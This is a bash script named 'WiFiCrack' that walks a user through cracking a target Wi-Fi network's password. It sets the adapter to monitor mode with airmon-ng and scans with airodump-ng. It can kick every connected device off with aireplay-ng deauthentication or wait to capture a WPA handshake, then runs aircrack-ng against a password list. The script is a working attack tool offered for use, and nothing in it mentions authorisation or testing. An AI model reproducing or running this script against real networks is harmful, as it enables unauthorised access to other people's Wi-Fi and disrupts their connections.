#! /bin/bash
clear
smile="(◕‿◕)"
msg="Hello, welcome to WiFiCrack"

# print smile first
echo -e "\n       $smile\n"
sleep 1

# typewriter effect for the message
for ((i=0;i<${#msg};i++)); do
  printf "%s" "${msg:i:1}"
  sleep 0.08
done

echo -e "\n"

sleep 2

echo "  "
echo "RULES ARE SIMPE : "
echo "  "
echo "  1) WAIT FOR YOUR TARGET WIFI TO APPEAR"
echo "  2) AFTER WIFI APPEAR PRESS q - BUTTON TWO TIMES"
echo "  3) ENTER YOUR TARGET WIFI NAME"
echo "  4) CHOOSE METHODD 1 - ANGRY : TURN OFF ALL CONNECTED DEVICES | 2 - SILENT MODE : WAITS DEVICE TO CONNEC"T 
echo "  5) WAIT TO CAPTURE HAND SHAKE"
echo "  6) AFTER CAPURE HAND SHAKE PRESS Q TWO TIMES"
echo "    "
echo "program is starting..."

airmon-ng start wlan0 2>/dev/null
airmon-ng check kill
sleep 2
airmon-ng start wlan0mon
sleep 2

echo "    "

read -p "program is ready! for continue press any button..." press


airodump-ng  -M wlan0mon --write f
echo "  "
read -p "enter target wifi name :  " wifi


mac=$(cat f-01.kismet.csv | grep "$wifi" | awk -F ";" '{print $4}')
ch=$(cat f-01.kismet.csv | grep "$wifi" | awk -F ";" '{print $6}')


echo "  "
echo  "CHOOSE ATTACK METHOD FOR CAPTURE HANDSHAKE"
echo "  "
echo  "1.ANGRY -- all hosts will be kicked"
echo  "2.SILANCE -- will wait for someone join wifi"
echo "  "

read -p "enter number of attack: " method


if [ "$method" -eq 2 ]
then

frames=("😀" "😃" "😄" "😁" "😆" "😎")
end=$((SECONDS+3))
i=0
while [ $SECONDS -lt $end ]; do
  printf "\rWaiting %s" "${frames[i]}"
  ((i=(i+1)%${#frames[@]}))
  sleep 0.2
done

echo -e "\rDone! 🎉"

airodump-ng -M wlan0mon  --bssid  $mac -c $ch -w "$wifi"

else

iwconfig wlan0mon channel $ch
echo "  "

echo "Loading..."
echo "  "


frames=("😀" "😃" "😄" "😁" "😆" "😎")
end=$((SECONDS+5))
i=0
while [ $SECONDS -lt $end ]; do
  printf "\rWaiting %s" "${frames[i]}"
  ((i=(i+1)%${#frames[@]}))
  sleep 0.2
done
echo -e "\rDone! 🎉"


aireplay-ng -0 10 -a $mac  wlan0mon & 

airodump-ng -M wlan0mon  --bssid  $mac -c $ch -w "$wifi" 
fi

echo "  "

read -p "congrants 🎉🎉🎉🎉🎉 press enter for password :D "

aircrack-ng "$wifi"-01.cap -w passwords.txt

./delete.sh
